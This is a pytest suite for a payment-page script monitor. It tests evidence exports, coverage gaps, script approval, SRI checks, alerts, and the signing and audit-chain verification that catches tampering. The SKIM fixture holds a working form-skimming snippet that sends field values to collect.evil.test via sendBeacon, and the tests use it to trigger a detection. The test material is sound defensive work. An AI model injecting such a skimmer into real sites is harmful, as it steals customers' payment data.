"""Evidence exports: coverage, inventory, checks, the audit head and verification."""

from __future__ import annotations

import copy
import hashlib
import json
import uuid
from collections.abc import Callable, Iterator
from datetime import UTC, datetime, timedelta
from typing import Any

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from sqlalchemy import delete, select, update
from sqlalchemy.ext.asyncio import AsyncSession

from script_sentinel import (
    audit,
    authorization,
    evidence,
    explain,
    findings,
    scanner,
    signing,
    sites,
)
from script_sentinel.db.models import (
    AuthorizationEvent,
    DeliveryStatus,
    Finding,
    FindingStatus,
    OutboxEvent,
    Page,
    PolicyKind,
    Scan,
    ScanTrigger,
    Script,
    Severity,
    Site,
    WebhookDelivery,
)
from script_sentinel.fetch import PageFetcher
from script_sentinel.render import FakeRenderer, RenderedScript
from script_sentinel.sites import ValidationError
from script_sentinel.webhooks import create_webhook
from tests.conftest import FixtureSite

START = datetime(2026, 10, 1, 9, tzinfo=UTC)
DAY = timedelta(days=1)
WIDGET = b"(function(){var q=window.q=[];q.push('load');})();\n"
SKIM = WIDGET.replace(
    b"q.push('load');",
    b"q.push('load');document.addEventListener('change',function(e){"
    b"navigator.sendBeacon('https://collect.evil.test/c',e.target.value)});",
)
CSP = "script-src 'self'; report-uri /csp"


def clock_from(start: datetime) -> Callable[[], datetime]:
    ticks: Iterator[int] = iter(range(10_000))
    return lambda: start + timedelta(seconds=next(ticks))


class Shop:
    """A checkout (payment page) and a product page, with a vendor script on a CDN."""

    def __init__(self, site: FixtureSite, cdn: FixtureSite) -> None:
        self.site = site
        self.cdn = cdn
        self.vendor = cdn.url("/sdk/widget.js")
        self.cdn.set("/sdk/widget.js", WIDGET, content_type="text/javascript")
        self.checkout(csp=CSP)
        self.site.page("/product", f'<script src="{self.vendor}"></script>')

    def checkout(self, *, csp: str | None = None, integrity: str | None = None) -> None:
        attr = f' integrity="{integrity}" crossorigin="anonymous"' if integrity else ""
        html = f'<script src="{self.vendor}"{attr}></script><script>pay();</script>'
        if csp:
            self.site.set("/checkout", html, content_security_policy_report_only=csp)
        else:
            self.site.set("/checkout", html)

    @property
    def inline(self) -> str:
        return self.site.url("/checkout#inline-1")


@pytest.fixture
def shop(fixture_site: FixtureSite, cdn: FixtureSite) -> Shop:
    return Shop(fixture_site, cdn)


async def _register(session: AsyncSession, shop: Shop, *, product: bool = True) -> None:
    await sites.create_site(
        session, name="shop", allowed_origins=[shop.site.origin], scan_interval_hours=24
    )
    await sites.add_page(session, "shop", url=shop.site.url("/checkout"), payment_page=True)
    if product:
        await sites.add_page(session, "shop", url=shop.site.url("/product"))
    # The pages were registered just before the first scan.
    await session.execute(update(Page).values(created_at=START - timedelta(hours=1)))
    await session.commit()


async def _scan(session: AsyncSession, at: datetime) -> Scan:
    async with PageFetcher() as fetcher:
        scan = await scanner.scan_site(
            session, "shop", fetcher, trigger=ScanTrigger.SCHEDULE, clock=clock_from(at)
        )
    await session.commit()
    return scan


async def _script(session: AsyncSession, locator: str) -> Script:
    return await session.scalar(select(Script).where(Script.locator == locator))  # type: ignore[return-value]


async def _approve_all(session: AsyncSession, shop: Shop, at: datetime) -> None:
    await authorization.create_policy(
        session,
        "shop",
        kind=PolicyKind.ORIGIN,
        match=shop.cdn.origin,
        actor="zeeshan",
        justification="Widget vendor, reviewed each quarter",
        clock=clock_from(at),
    )
    await authorization.approve_script(
        session,
        "shop",
        (await _script(session, shop.inline)).id,
        actor="zeeshan",
        justification="Starts the payment form",
        clock=clock_from(at),
    )
    await session.commit()


async def _build(session: AsyncSession, until: datetime, **kwargs: Any) -> dict[str, Any]:
    return await evidence.build(session, "shop", until=until, clock=lambda: until + DAY, **kwargs)


def _check(doc: dict[str, Any], check_id: str) -> dict[str, Any]:
    return next(c for c in doc["checks"] if c["id"] == check_id)


def _page(doc: dict[str, Any], url: str) -> dict[str, Any]:
    return next(p for p in doc["pages"] if p["url"] == url)


def _entry(doc: dict[str, Any], locator: str) -> dict[str, Any]:
    return next(s for s in doc["inventory"] if s["locator"] == locator)


# --- The period ---------------------------------------------------------------------------


def test_the_period_defaults_to_90_days_and_is_validated() -> None:
    assert evidence.period(now=START) == (START - timedelta(days=90), START)
    naive = datetime(2026, 9, 1)
    assert evidence.period(since=naive, now=START) == (datetime(2026, 9, 1, tzinfo=UTC), START)
    plus4 = datetime(2026, 9, 30, 13, tzinfo=UTC).astimezone(
        datetime.fromisoformat("2026-01-01T00:00+04:00").tzinfo
    )
    assert evidence.period(until=plus4, days=1, now=START) == (
        datetime(2026, 9, 29, 13, tzinfo=UTC),
        datetime(2026, 9, 30, 13, tzinfo=UTC),
    )
    with pytest.raises(ValidationError, match="1 to 400 days"):
        evidence.period(days=0, now=START)
    with pytest.raises(ValidationError, match="start must be before"):
        evidence.period(since=START, until=START, now=START)
    with pytest.raises(ValidationError, match="at most 400 days"):
        evidence.period(since=START - timedelta(days=401), now=START)


# --- Coverage -----------------------------------------------------------------------------


async def test_a_site_without_payment_pages_fails_the_first_check(session: AsyncSession) -> None:
    await sites.create_site(
        session, name="shop", allowed_origins=["https://shop.test"], scan_interval_hours=24
    )
    await session.commit()
    doc = await _build(session, START)
    registered = _check(doc, "payment_pages.registered")
    assert registered["status"] == "fail"
    assert registered["requirement"] == "6.4.3"
    assert doc["pages"] == []
    assert doc["inventory"] == []
    assert doc["audit"]["head_at_end"] is None
    assert doc["audit"]["chain"] == {
        "ok": True,
        "events": 0,
        "head_hash": audit.GENESIS_HASH,
        "first_bad_seq": None,
        "problem": None,
    }
    assert doc["result"] == {"pass": 8, "warn": 1, "fail": 1}
    assert _check(doc, "findings.handled")["detail"] == "no findings in the period"
    text = evidence.render_markdown(doc)
    assert "no events yet" in text
    assert "No page was inventoried in the period." in text
    assert "No scans in the period." in text
    assert "No findings in the period." in text
    assert "No webhooks are configured." in text


async def test_weekly_coverage_measures_gaps_between_successful_inventories(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    for offset in (0, 3, 12):
        await _scan(session, START + offset * DAY)
    doc = await _build(session, START + 14 * DAY, since=START - DAY)
    checkout = _page(doc, shop.site.url("/checkout"))
    assert checkout["inventories"] == 3
    assert checkout["last_inventory_at"].startswith("2026-10-13T09:00")
    assert checkout["longest_gap_hours"] == 216.0  # day 3 to day 12
    [gap] = checkout["gaps_over_7_days"]
    assert gap["hours"] == 216.0
    assert gap["open_at_end"] is False
    weekly = _check(doc, "payment_pages.weekly")
    assert weekly["status"] == "fail"
    assert weekly["items"] == [
        f"{checkout['url']}: no successful inventory from {gap['from']} to {gap['to']} (216.0h)"
    ]

    # Measured to the end of the period: a gap still open then counts too.
    later = await _build(session, START + 22 * DAY)
    [_, still_open] = _page(later, shop.site.url("/checkout"))["gaps_over_7_days"]
    assert still_open["open_at_end"] is True
    assert _check(later, "payment_pages.weekly")["items"][1].endswith(
        ", still open at the end of the period"
    )

    # A period starting mid-way measures from the last inventory before it.
    recent = await _build(session, START + 13 * DAY, since=START + 4 * DAY)
    checkout = _page(recent, shop.site.url("/checkout"))
    assert checkout["inventories"] == 1
    assert checkout["gaps_over_7_days"][0]["from"].startswith("2026-10-04T09:00")
    assert recent["scans"]["total"] == 1


async def test_regular_checks_pass_and_failed_fetches_warn(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    await _scan(session, START + 6 * DAY)
    shop.site.set("/checkout", "down", status=503)
    await _scan(session, START + 7 * DAY)
    doc = await _build(session, START + 8 * DAY, since=START)
    assert _check(doc, "payment_pages.weekly")["status"] == "pass"
    failures = _check(doc, "payment_pages.failures")
    assert failures["status"] == "warn"
    assert failures["items"] == [f"{shop.site.url('/checkout')}: 1 http_error"]
    assert _page(doc, shop.site.url("/checkout"))["failures"] == {"http_error": 1}
    assert doc["scans"]["by_status"] == {"completed": 2, "partial": 1}
    assert doc["scans"]["by_trigger"] == {"schedule": 3}
    assert doc["scans"]["scans"][-1]["pages_failed"] == 1


async def test_robots_refusals_are_counted_as_skips(session: AsyncSession, shop: Shop) -> None:
    shop.site.set("/robots.txt", "User-agent: *\nDisallow: /checkout\n", content_type="text/plain")
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    checkout = _page(doc, shop.site.url("/checkout"))
    assert checkout["skipped_by_robots"] == 1
    assert checkout["inventories"] == 0
    assert checkout["headers"] is None
    authorized = _check(doc, "inventory.authorized")
    assert authorized["status"] == "fail"
    assert authorized["detail"] == "1 page(s) without an inventory"
    assert authorized["items"] == [f"{checkout['url']}: no inventory in the period"]


# --- Inventory ----------------------------------------------------------------------------


async def test_inventory_records_status_at_the_last_inventory_and_justifications(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    authorized = _check(doc, "inventory.authorized")
    assert authorized["status"] == "fail"
    assert authorized["detail"] == "2 script(s) not approved"
    assert sorted(authorized["items"]) == sorted(
        [
            f"{shop.inline}: pending on {shop.site.url('/checkout')}",
            f"{shop.vendor}: pending on {shop.site.url('/checkout')}, {shop.site.url('/product')}",
        ]
    )

    await _approve_all(session, shop, START + DAY)
    # Approved after that inventory: the export says what was true then, and what is now.
    doc = await _build(session, START + DAY + timedelta(hours=2))
    vendor = _entry(doc, shop.vendor)
    assert vendor["status_at_inventory"] == "pending"
    assert vendor["status_now"] == "approved"
    assert vendor["justification"] == "Widget vendor, reviewed each quarter"
    assert vendor["justification_source"] == "policy"
    assert vendor["policy"] == f"origin policy {shop.cdn.origin}"

    await _scan(session, START + 2 * DAY)
    doc = await _build(session, START + 3 * DAY)
    assert _check(doc, "inventory.authorized")["status"] == "pass"
    assert _check(doc, "inventory.justified")["status"] == "pass"
    vendor = _entry(doc, shop.vendor)
    assert vendor["status_at_inventory"] == "approved"
    assert vendor["pages"] == [shop.site.url("/checkout"), shop.site.url("/product")]
    assert vendor["payment_page"] is True
    assert vendor["discovery"] == ["static"]
    assert vendor["kind"] == "external"
    assert vendor["body"]["sha384"] == hashlib.sha384(WIDGET).hexdigest()
    assert vendor["body"]["sri"].startswith("sha384-")
    assert vendor["body"]["size_bytes"] == len(WIDGET)
    inline = _entry(doc, shop.inline)
    assert inline["justification"] == "Starts the payment form"
    assert inline["justification_source"] == "decision"
    assert inline["decided_by"] == "zeeshan"
    assert inline["kind"] == "inline"
    assert inline["body"]["sri"].startswith("sha384-")
    # Payment page scripts come first.
    assert [s["payment_page"] for s in doc["inventory"]] == [True, True]

    # An approval that lost its text (an old row, a manual edit) is called out.
    await session.execute(
        update(Script).where(Script.locator == shop.inline).values(justification=None)
    )
    await session.commit()
    justified = _check(await _build(session, START + 3 * DAY), "inventory.justified")
    assert justified["status"] == "fail"
    assert justified["items"] == [shop.inline]


async def test_the_least_authorized_status_across_pages_counts(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    await _approve_all(session, shop, START)
    # The product page is inventoried again (approved); the checkout keeps its pending one.
    await sites.remove_page(session, "shop", shop.site.url("/checkout"))
    await session.commit()
    await _scan(session, START + DAY)
    doc = await _build(session, START + 2 * DAY)
    assert _entry(doc, shop.vendor)["status_at_inventory"] == "pending"
    checkout = _page(doc, shop.site.url("/checkout"))
    assert checkout["monitored"] is False
    assert checkout["payment_page"] is True
    assert checkout["added_at"] is None
    # No monitored payment page is left.
    assert _check(doc, "payment_pages.registered")["status"] == "fail"
    assert "(no longer monitored)" in evidence.render_markdown(doc)


async def test_integrity_mismatches_fail_and_unfetched_scripts_warn(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop, product=False)
    shop.checkout(csp=CSP, integrity="sha384-" + "A" * 64)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    integrity = _check(doc, "inventory.integrity")
    assert integrity["status"] == "fail"
    assert integrity["detail"] == "1 integrity mismatch(es)"
    vendor = _entry(doc, shop.vendor)
    assert vendor["integrity_attribute"] is True
    assert vendor["sri_status"] == "mismatch"

    shop.checkout(csp=CSP)
    shop.cdn.set("/sdk/widget.js", "gone", status=404)
    await _scan(session, START + DAY)
    doc = await _build(session, START + 2 * DAY)
    integrity = _check(doc, "inventory.integrity")
    assert integrity["status"] == "warn"
    assert integrity["detail"] == "1 script(s) not hashed"
    assert _entry(doc, shop.vendor)["body"] is None
    assert _entry(doc, shop.vendor)["sri_status"] is None


# --- Headers ------------------------------------------------------------------------------


async def test_security_headers_are_reported_with_their_changes(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    shop.checkout(csp="script-src 'self' 'nonce-x'")
    await _scan(session, START + DAY)
    shop.checkout()
    await _scan(session, START + 2 * DAY)
    doc = await _build(session, START + 3 * DAY)
    checkout = _page(doc, shop.site.url("/checkout"))
    assert checkout["header_changes_total"] == 2
    assert [c["changed"] for c in checkout["header_changes"]] == [
        ["content-security-policy-report-only"],
        ["content-security-policy-report-only"],
    ]
    assert checkout["headers"]["summary"] == "no security headers"
    headers = _check(doc, "headers.monitored")
    assert headers["status"] == "warn"
    assert headers["items"] == [checkout["url"]]

    shop.site.set(
        "/checkout",
        f'<meta http-equiv="Content-Security-Policy" content="{CSP}">'
        f'<script src="{shop.vendor}"></script><script>pay();</script>',
    )
    await _scan(session, START + 3 * DAY)
    doc = await _build(session, START + 4 * DAY)
    checkout = _page(doc, shop.site.url("/checkout"))
    assert checkout["header_changes"][-1]["changed"] == ["<meta> content-security-policy"]
    headers = _check(doc, "headers.monitored")
    assert headers["status"] == "pass"
    assert headers["detail"] == "headers captured on every inventory; 3 change(s) recorded"
    assert "Security header changes:" in evidence.render_markdown(doc)


# --- Findings, explanations and alerts ----------------------------------------------------


async def test_findings_are_reported_with_how_they_were_handled(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    shop.cdn.set("/sdk/widget.js", SKIM, content_type="text/javascript")
    await _scan(session, START + DAY)
    doc = await _build(session, START + 2 * DAY)
    [item] = doc["findings"]["findings"]
    assert item["severity"] == "critical"
    assert item["status"] == "open"
    assert item["payment_page"] is True
    assert item["explanations"] == []
    assert item["raised_before_period"] is False
    handled = _check(doc, "findings.handled")
    assert handled["status"] == "fail"
    assert handled["items"] == [f"critical: {item['title']} (open, {item['id']})"]
    assert doc["findings"]["by_severity"] == {"critical": 1}
    assert "Explanations" not in evidence.render_markdown(doc)

    finding_id = uuid.UUID(item["id"])
    await explain.explain_finding(session, finding_id, explain.BuiltinExplainer())
    await findings.set_status(
        session,
        finding_id,
        FindingStatus.RESOLVED,
        actor="zeeshan",
        note="Vendor confirmed a compromise; rolled back and pinned with SRI",
        clock=lambda: START + DAY + timedelta(hours=3),
    )
    await session.commit()
    doc = await _build(session, START + 2 * DAY)
    [item] = doc["findings"]["findings"]
    assert item["status"] == "resolved"
    assert item["hours_to_resolve"] == 3.0
    assert item["status_changed_by"] == "zeeshan"
    [explained] = item["explanations"]
    assert explained["explainer"] == "builtin"
    assert explained["summary"].startswith(f"{shop.vendor} changed on a payment page.")
    assert _check(doc, "findings.handled")["detail"] == "all 1 finding(s) resolved"
    text = evidence.render_markdown(doc)
    assert "Explanations (advisory; severities come from the rules):" in text
    assert "Vendor confirmed a compromise" in text

    # Resolved before the next period began: not part of it.
    assert (await _build(session, START + 30 * DAY, since=START + 5 * DAY))["findings"][
        "total"
    ] == 0


async def test_open_findings_from_before_the_period_are_included(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    shop.site.page("/product", f'<script src="{shop.vendor}"></script><script>x();</script>')
    await _scan(session, START + DAY)
    await session.execute(update(Finding).values(severity=Severity.LOW))
    await session.commit()
    doc = await _build(session, START + 30 * DAY, since=START + 10 * DAY)
    [item] = doc["findings"]["findings"]
    assert item["raised_before_period"] is True
    handled = _check(doc, "findings.handled")
    assert handled["status"] == "warn"
    assert handled["detail"] == "1 lower-severity finding(s) unresolved"


async def test_alerts_list_webhooks_without_their_urls_and_count_deliveries(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    alerts = _check(doc, "alerts.configured")
    assert alerts["status"] == "warn"
    assert alerts["detail"] == "no enabled webhook receives findings.raised for this site"

    secret_url = "https://hooks.slack.test/services/T000/B000/s3cr3t"
    await create_webhook(session, name="soc", url=secret_url, site_name="shop")
    await create_webhook(session, name="ops", url="https://ops.test/hook", events=["scan.failed"])
    await session.commit()
    shop.cdn.set("/sdk/widget.js", SKIM, content_type="text/javascript")
    await _scan(session, START + DAY)
    doc = await _build(session, START + 2 * DAY)
    assert "s3cr3t" not in json.dumps(doc)
    assert [h["name"] for h in doc["alerts"]["webhooks"]] == ["ops", "soc"]
    assert doc["alerts"]["webhooks"][0]["scope"] == "all sites"
    assert doc["alerts"]["webhooks"][1] == {
        "name": "soc",
        "scope": "site",
        "events": ["findings.raised", "scan.failed", "scan.recovered"],
        "min_severity": "medium",
        "format": "json",
        "enabled": True,
    }
    assert doc["alerts"]["total"] == 1
    assert doc["alerts"]["by_kind"] == {"findings.raised": 1}
    assert doc["alerts"]["deliveries"] == {"pending": 1, "delivered": 0, "failed": 0}
    [event] = doc["alerts"]["events"]
    assert event["deliveries"] == {"pending": 1}
    alerts = _check(doc, "alerts.configured")
    assert alerts["status"] == "pass"
    assert alerts["detail"] == "findings are sent to soc; 0 delivered"

    await session.execute(update(WebhookDelivery).values(status=DeliveryStatus.FAILED))
    await session.commit()
    alerts = _check(await _build(session, START + 2 * DAY), "alerts.configured")
    assert alerts["status"] == "warn"
    assert alerts["detail"] == "1 alert delivery(ies) failed for good in the period"
    assert (await session.scalar(select(OutboxEvent.kind))) is not None


# --- The audit head and verification ------------------------------------------------------


async def _events(session: AsyncSession) -> list[AuthorizationEvent]:
    return list(await session.scalars(select(AuthorizationEvent).order_by(AuthorizationEvent.seq)))


async def test_the_audit_head_is_the_last_event_by_the_end_of_the_period(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    await _approve_all(session, shop, START + 2 * DAY)
    doc = await _build(session, START + DAY)
    events = await _events(session)
    first_scan = [e for e in events if e.created_at <= START + DAY]
    assert doc["audit"]["head_at_end"]["seq"] == first_scan[-1].seq
    assert doc["audit"]["head_at_end"]["hash"] == first_scan[-1].hash
    assert doc["audit"]["events_in_period"] == len(first_scan)
    assert [e["seq"] for e in doc["audit"]["events"]] == [e.seq for e in first_scan]
    # The chain itself is verified in full, whatever the period.
    assert doc["audit"]["chain"]["events"] == len(events)
    assert doc["audit"]["chain"]["head_hash"] == events[-1].hash


async def test_documents_verify_and_detect_edits(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    assert doc["digest"]["value"] == evidence.canonical_digest(doc)
    saved = json.loads(json.dumps(doc))
    assert evidence.verify_document(saved) == []
    assert await evidence.verify_against(session, saved) == []

    edited = copy.deepcopy(saved)
    edited["inventory"][0]["status_at_inventory"] = "approved"
    assert evidence.verify_document(edited) == [
        "the digest doesn't match the contents: the document was changed after export"
    ]
    assert evidence.verify_document([1]) == ["not an evidence document (expected a JSON object)"]
    assert evidence.verify_document({**saved, "schema": "x"}) == [
        f"unknown schema 'x' (expected {evidence.SCHEMA})"
    ]
    assert evidence.verify_document({**saved, "digest": {"algorithm": "md5"}}) == [
        "the document has no sha256 digest"
    ]


async def test_signed_documents_verify_against_the_trusted_key(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    signer = signing.Signer(Ed25519PrivateKey.generate())
    public = signer.key.public_key()
    doc = json.loads(json.dumps(await _build(session, START + DAY, signer=signer)))
    assert doc["signature"]["key_id"] == signer.key_id
    # Signing doesn't change the digest: an unsigned export of the same data has it too.
    unsigned = await _build(session, START + DAY)
    assert doc["digest"] == unsigned["digest"]
    assert evidence.verify_document(doc) == []
    assert evidence.verify_document(doc, [public]) == []
    check = evidence.signature_check(doc, [public])
    assert check.ok
    assert check.trusted
    assert check.key_id == signer.key_id
    assert await evidence.verify_against(session, doc) == []

    # Unsigned documents still verify on their own, but not against a trusted key.
    assert evidence.verify_document(unsigned) == []
    assert evidence.verify_document(unsigned, [public]) == [
        "the document is not signed, and a trusted public key was given"
    ]

    # Edit, recompute the digest and keep the old signature: the signature breaks.
    edited = copy.deepcopy(doc)
    edited["result"] = {"pass": 10, "warn": 0, "fail": 0}
    edited["digest"]["value"] = evidence.canonical_digest(edited)
    assert evidence.verify_document(edited) == [
        f"the signature by key {signer.key_id} doesn't match: the document changed after signing"
    ]
    # Strip the signature: fine on its own, refused against the trusted key.
    stripped = {k: v for k, v in edited.items() if k != "signature"}
    assert evidence.verify_document(stripped) == []
    assert evidence.verify_document(stripped, [public]) == [
        "the document is not signed, and a trusted public key was given"
    ]
    # Re-sign with another key: intact, but not by the trusted key.
    forger = signing.Signer(Ed25519PrivateKey.generate())
    forged = evidence.sign(copy.deepcopy(edited), forger)
    assert evidence.verify_document(forged) == []
    assert evidence.verify_document(forged, [public]) == [
        f"signed by key {forger.key_id}, which is not a trusted key ({signer.key_id})"
    ]
    # Signing again replaces the signature rather than signing the old one.
    assert (
        evidence.sign(copy.deepcopy(forged), signer)["signature"]
        == evidence.sign(copy.deepcopy(stripped), signer)["signature"]
    )


async def test_markdown_states_the_signature(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop)
    await _scan(session, START)
    signer = signing.Signer(Ed25519PrivateKey.generate())
    signed = evidence.render_markdown(await _build(session, START + DAY, signer=signer))
    assert f"- **Signature:** Ed25519, key `{signer.key_id}`\n" in signed
    unsigned = evidence.render_markdown(await _build(session, START + DAY))
    assert "- **Signature:** not signed\n" in unsigned


async def test_verify_against_detects_a_rewritten_or_shortened_trail(
    session: AsyncSession, shop: Shop
) -> None:
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    head_seq = doc["audit"]["head_at_end"]["seq"]
    events = await _events(session)

    # Rebuild the whole chain with one reason changed: it verifies, but the head moved.
    events[0].reason = "approved long ago"
    prev = audit.GENESIS_HASH
    for event in events:
        event.prev_hash = prev
        event.hash = prev = audit.event_hash(event)
    await session.commit()
    assert (await audit.verify_chain(session, events[0].site_id)).ok
    assert await evidence.verify_against(session, doc) == [
        f"audit event #{head_seq} has a different hash now: the trail was rewritten"
    ]

    # Editing a row without rebuilding breaks the chain.
    await session.execute(
        update(AuthorizationEvent).where(AuthorizationEvent.seq == 1).values(actor="mallory")
    )
    await session.commit()
    problems = await evidence.verify_against(session, doc)
    assert problems[-1] == (
        "the audit trail breaks at event 1: the event's contents do not match its hash"
    )

    # Dropping the newest events doesn't break the chain, but the head is gone.
    await session.execute(delete(AuthorizationEvent).where(AuthorizationEvent.seq >= head_seq))
    await session.commit()
    assert f"audit event #{head_seq} is gone" in await evidence.verify_against(session, doc)


async def test_verify_against_checks_it_is_the_same_site(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop)
    doc = await _build(session, START)
    assert await evidence.verify_against(
        session, {**doc, "site": {**doc["site"], "name": "other"}}
    ) == ["site 'other' is not in this database"]
    assert await evidence.verify_against(
        session, {**doc, "site": {**doc["site"], "id": str(uuid.uuid4())}}
    ) == ["site 'shop' has a different id here: it was recreated"]
    # No events yet: nothing to anchor, and nothing wrong.
    assert doc["audit"]["head_at_end"] is None
    assert await evidence.verify_against(session, doc) == []


# --- Markdown -----------------------------------------------------------------------------


async def test_markdown_renders_every_section(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop)
    await _scan(session, START)
    await create_webhook(session, name="soc", url="https://soc.test/hook", site_name="shop")
    await session.commit()
    doc = await _build(session, START + DAY)
    text = evidence.render_markdown(doc)
    assert text.startswith("# Script integrity evidence: shop\n")
    for heading in ("Checks", "Pages", "Script inventory", "Scans", "Findings", "Alerts"):
        assert f"\n## {heading}\n" in text
    assert "\n## Audit trail\n" in text
    assert f"`{doc['digest']['value']}`" in text
    assert "| **FAIL** | 6.4.3 | Every payment page script was authorized |" in text
    assert "**Every payment page script was authorized** (fail):" in text
    assert "| soc | site | findings.raised, scan.failed, scan.recovered | medium | True |" in text
    assert "1 scan(s) between 2026-10-01 09:00 and 2026-10-01 09:00: 1 completed." in text
    assert text.endswith("\n")


def test_markdown_escapes_cells() -> None:
    assert evidence._cell(None) == "-"
    assert evidence._cell("") == "-"
    assert evidence._cell("a|b\\c\nd") == "a\\|b\\\\c d"


async def test_markdown_shortens_long_lists(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop)
    await _scan(session, START)
    doc = await _build(session, START + DAY)
    doc["checks"][3]["items"] = [f"item {i}" for i in range(60)]
    doc["scans"]["scans"] = doc["scans"]["scans"] * 30
    doc["scans"]["total"] = 30
    doc["site"]["render_pages"] = True
    text = evidence.render_markdown(doc)
    assert "- item 49\n- … and 10 more" in text
    assert "The last 25 of 30 are shown; the JSON lists more." in text
    assert "; pages rendered" in text


async def test_long_periods_list_the_most_recent_rows(
    session: AsyncSession, shop: Shop, monkeypatch: pytest.MonkeyPatch
) -> None:
    for name in (
        "MAX_LISTED_SCANS",
        "MAX_LISTED_FINDINGS",
        "MAX_LISTED_ALERTS",
        "MAX_LISTED_EVENTS",
        "MAX_HEADER_CHANGES",
    ):
        monkeypatch.setattr(evidence, name, 1)
    await _register(session, shop)
    await _scan(session, START)
    shop.checkout()
    shop.cdn.set("/sdk/widget.js", SKIM, content_type="text/javascript")
    await _scan(session, START + DAY)
    shop.checkout(csp=CSP)
    await _scan(session, START + 2 * DAY)
    doc = await _build(session, START + 3 * DAY)
    assert (doc["scans"]["total"], doc["scans"]["listed"]) == (3, 1)
    assert doc["scans"]["scans"][0]["started_at"].startswith("2026-10-03")
    assert doc["audit"]["listed"] == 1
    assert doc["audit"]["events_in_period"] > 1
    checkout = _page(doc, shop.site.url("/checkout"))
    assert (checkout["header_changes_total"], len(checkout["header_changes"])) == (2, 1)
    assert doc["findings"]["listed"] == 1
    assert (doc["alerts"]["total"], doc["alerts"]["listed"]) == (1, 1)


async def test_unknown_sites_are_not_found(session: AsyncSession) -> None:
    with pytest.raises(sites.NotFoundError):
        await evidence.build(session, "nope")
    assert evidence.has_failures({"checks": [{"status": "fail"}]})
    assert not evidence.has_failures({})


async def test_rendered_scripts_say_what_loaded_them(session: AsyncSession, shop: Shop) -> None:
    await _register(session, shop, product=False)
    await session.execute(update(Site).values(render_pages=True))
    await session.commit()
    chat = shop.cdn.url("/chat.js")
    shop.cdn.set("/chat.js", "chat();", content_type="text/javascript")
    renderer = FakeRenderer(
        {
            shop.site.url("/checkout"): [
                RenderedScript(src=shop.vendor),
                RenderedScript(src=None, body="pay();"),
                RenderedScript(src=chat, initiator=shop.vendor, connected=False),
            ]
        }
    )
    async with PageFetcher() as fetcher:
        await scanner.scan_site(
            session,
            "shop",
            fetcher,
            trigger=ScanTrigger.SCHEDULE,
            renderer=renderer,
            clock=clock_from(START),
        )
    await session.commit()
    entry = _entry(await _build(session, START + DAY), chat)
    assert entry["discovery"] == ["injected"]
    assert entry["loaded_by"] == [shop.vendor]
